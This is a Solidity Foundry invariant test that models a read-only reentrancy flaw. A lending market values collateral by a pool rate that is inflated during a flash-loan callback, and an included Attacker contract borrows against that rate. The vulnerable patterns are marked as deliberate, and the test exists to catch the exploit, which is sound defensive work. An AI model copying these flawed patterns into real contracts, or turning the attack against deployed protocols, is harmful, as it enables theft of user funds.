// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";

interface IFlashCallback {
    function onFlashLoan(uint256 amount) external;
}

/// Pool whose reported rate depends on live balances, and which offers a flash loan.
contract PoolStub {
    uint256 public tokenBalance = 1_000_000e18;
    uint256 public totalShares = 1_000_000e18;

    // BUG SHAPE: rate derived from mutable balances
    function getRate() external view returns (uint256) {
        return (tokenBalance * 1e18) / totalShares;
    }

    // BUG SHAPE: during the callback the pool's balances (and therefore getRate) are transient
    function flashLoan(uint256 amount, address receiver) external {
        tokenBalance += amount; // borrowed tokens are momentarily credited to the pool
        IFlashCallback(receiver).onFlashLoan(amount);
        tokenBalance -= amount; // and removed again afterwards
    }
}

/// Lending market that trusts getRate() as collateral value (the read-only reentrancy victim).
contract MarketStub {
    PoolStub public pool;
    mapping(address => uint256) public shares;
    mapping(address => uint256) public debt;
    uint256 public totalDebt;

    constructor(PoolStub p) { pool = p; }

    function depositShares(uint256 s) external { shares[msg.sender] += s; }

    function collateralValue(address who) public view returns (uint256) {
        return (shares[who] * pool.getRate()) / 1e18;
    }

    function borrow(uint256 amt) external {
        require(debt[msg.sender] + amt <= (collateralValue(msg.sender) * 80) / 100, "over");
        debt[msg.sender] += amt;
        totalDebt += amt;
    }
}

contract Attacker is IFlashCallback {
    PoolStub public pool;
    MarketStub public market;
    address public immutable owner;

    constructor(PoolStub p, MarketStub m) { pool = p; market = m; owner = msg.sender; }

    function run(uint256 loan) external {
        market.depositShares(1_000e18);
        pool.flashLoan(loan, address(this)); // the borrow happens inside the callback
    }

    function onFlashLoan(uint256) external {
        // during the callback the pool's rate is inflated: borrow against it
        market.borrow(market.collateralValue(address(this)) * 80 / 100);
    }
}

contract ReadOnlyHandler is Test {
    PoolStub public pool;
    MarketStub public market;

    constructor(PoolStub p, MarketStub m) { pool = p; market = m; }

    function attack(uint256 loan) public {
        loan = bound(loan, 0, 900_000e18);
        Attacker a = new Attacker(pool, market);
        try a.run(loan) {} catch {}
    }
}

contract ReadOnlyReentrancyInvariantTest is Test {
    PoolStub pool;
    MarketStub market;
    ReadOnlyHandler handler;

    function setUp() public {
        pool = new PoolStub();
        market = new MarketStub(pool);
        handler = new ReadOnlyHandler(pool, market);
        targetContract(address(handler));
    }

    /// Once the pool has settled, debt must still be covered by collateral at the settled rate.
    function invariant_debt_covered_after_settlement() public view {
        uint256 settledRate = pool.getRate();
        assertEq(settledRate, 1e18, "rate moved");
        assertEq(market.totalDebt(), 0, "borrowed against a mid-callback rate");
    }
}
